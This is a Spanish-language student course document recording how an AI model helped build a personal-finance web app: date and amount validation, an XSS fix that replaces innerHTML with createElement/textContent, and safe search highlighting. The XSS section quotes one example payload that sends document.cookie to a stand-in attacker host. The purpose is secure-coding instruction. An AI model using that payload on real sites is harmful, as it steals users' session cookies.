# USO_IA.md — Documentación de Apoyo con IA

**Proyecto:** FinanzApp — Control de Finanzas Personales  
**Herramienta:** Claude (Anthropic) — claude-sonnet  
**Curso:** Calidad de Componentes de Software · Sumativa 2  

---

## ¿Por qué usamos IA?

La IA fue utilizada como asistente técnico en tres momentos específicos donde la generación de código correcto requería conocimiento especializado: expresiones regulares, seguridad XSS y técnicas avanzadas de manipulación del DOM. En todos los casos el equipo revisó, comprendió y adaptó el código antes de integrarlo.

---

## Prompt #01 — Validación de monto y fecha

### Prompt enviado
```
Necesito validar en JavaScript dos campos de un formulario de finanzas:
1. Campo monto en CLP: debe aceptar solo números enteros positivos, mayor a 0 
   y menor o igual a 100 millones. El usuario puede ingresar puntos como 
   separadores de miles (ej: 350.000).
2. Campo fecha: la fecha no puede ser futura (mayor a hoy) ni mayor a 2 años 
   hacia atrás.
Para cada caso retorna un objeto {esValido: boolean, mensaje: string}.
Escríbelo como función validarCampo(valor, tipo) reutilizable.
```

### Código generado (fragmento)
```javascript
case 'monto': {
  const n = parseInt(val.replace(/\./g, ''), 10);
  if (isNaN(n) || n <= 0)   return { esValido: false, mensaje: 'Ingresa un número entero positivo.' };
  if (n > 100_000_000)      return { esValido: false, mensaje: 'El monto no puede superar $100.000.000.' };
  break;
}
case 'fecha': {
  const d = new Date(val + 'T00:00:00');
  if (isNaN(d.getTime()))   return { esValido: false, mensaje: 'Fecha inválida.' };
  const hoy = new Date(); hoy.setHours(0,0,0,0);
  const dosAnios = new Date(); dosAnios.setFullYear(dosAnios.getFullYear() - 2);
  if (d > hoy)              return { esValido: false, mensaje: 'La fecha no puede ser futura.' };
  if (d < dosAnios)         return { esValido: false, mensaje: `No puede ser anterior a ${dosAnios.toLocaleDateString('es-CL')}.` };
  break;
}
```

### Mejora aplicada
El aporte más relevante fue el **límite de 2 años hacia atrás** (edge case no considerado originalmente que protege contra datos de fechas absurdas) y el uso de `toLocaleDateString('es-CL')` para mostrar el mensaje de error con la fecha en formato chileno. Se marcaron las líneas con `// [IA-ASISTIDO]`.

---

## Prompt #02 — Prevención XSS con createElement

### Prompt enviado
```
Tengo una función crearItemTx() que construye tarjetas de transacciones 
usando innerHTML con datos del usuario:

  item.innerHTML = `<div class="tx-desc">${tx.descripcion}</div>
                    <span>${tx.email}</span>`;

¿Cuál es el riesgo concreto de XSS y cómo la refactorizo completamente 
para que use solo createElement y textContent? Necesita quedar modular.
```

### Código antes (vulnerable)
```javascript
// ANTES — vulnerable a XSS
item.innerHTML = `
  <div class="tx-desc">${tx.descripcion}</div>
  <span>${tx.email}</span>
`;
```

### Código después (seguro)
```javascript
// DESPUÉS — [IA-ASISTIDO] patrón seguro
const desc = document.createElement('div');
desc.className = 'tx-desc';
desc.textContent = tx.descripcion; // textContent nunca ejecuta HTML
info.appendChild(desc);
```

### Mejora aplicada
La IA explicó que si un usuario ingresa `<script>fetch('evil.com?c='+document.cookie)</script>` como descripción, el `innerHTML` lo ejecutaría. Se refactorizó `crearItemTx()` usando `createElement` + `textContent` para cada elemento. También propuso `sanitizarTexto()` que escapa los 5 chars peligrosos (`& < > " '`) **antes de almacenar** en el arreglo.

---

## Prompt #03 — Búsqueda en tiempo real sin innerHTML

### Prompt enviado
```
¿Cómo implemento búsqueda en tiempo real sobre un arreglo de objetos 
JavaScript que filtre por descripción, categoría y email simultáneamente, 
y que resalte el texto encontrado dentro de los elementos del DOM sin 
usar innerHTML con los datos del usuario?
```

### Código generado
```javascript
// Búsqueda multi-campo — [IA-ASISTIDO] Claude Prompt #03
res = res.filter(t =>
  t.descripcion.toLowerCase().includes(q) ||
  t.categoria.toLowerCase().includes(q)   ||
  t.email.toLowerCase().includes(q)
);

// Resaltado seguro — [IA-ASISTIDO] técnica TreeWalker
function resaltarTexto(contenedor, busqueda) {
  const walker = document.createTreeWalker(contenedor, NodeFilter.SHOW_TEXT);
  const nodos = [];
  let n;
  while ((n = walker.nextNode())) nodos.push(n);
  nodos.forEach(nodoTexto => {
    const idx = nodoTexto.textContent.toLowerCase().indexOf(busqueda.toLowerCase());
    if (idx === -1) return;
    const coincidencia = nodoTexto.splitText(idx);
    coincidencia.splitText(busqueda.length);
    const mark = document.createElement('mark');
    coincidencia.parentNode.insertBefore(mark, coincidencia);
    mark.appendChild(coincidencia);
  });
}
```

### Mejora aplicada
La técnica de `TreeWalker` + `splitText()` fue nueva para el equipo. La IA la presentó como la única forma segura de resaltar texto sin `innerHTML`. Opera sobre nodos de texto puros (no HTML), eliminando el riesgo de inyección. Se integró en `resaltarTexto()` con comentario `// [IA-ASISTIDO]`.

---

## Reflexión crítica

| Aspecto | Evaluación del equipo |
|---------|----------------------|
| ¿La IA reemplazó el desarrollo? | No. Aportó técnicas puntuales que el equipo integró y adaptó |
| ¿Se comprendió el código generado? | Sí, se puede explicar cada línea en la defensa |
| ¿Qué hizo el equipo sin IA? | Arquitectura general, diseño, flujo de datos, lógica de negocio |
| ¿Qué hizo la IA? | Regex, validación de fechas, patrón DOM seguro, técnica TreeWalker |

El uso de IA aceleró la implementación de seguridad y validaciones complejas, permitiendo enfocarse en la experiencia de usuario y la calidad del código global.
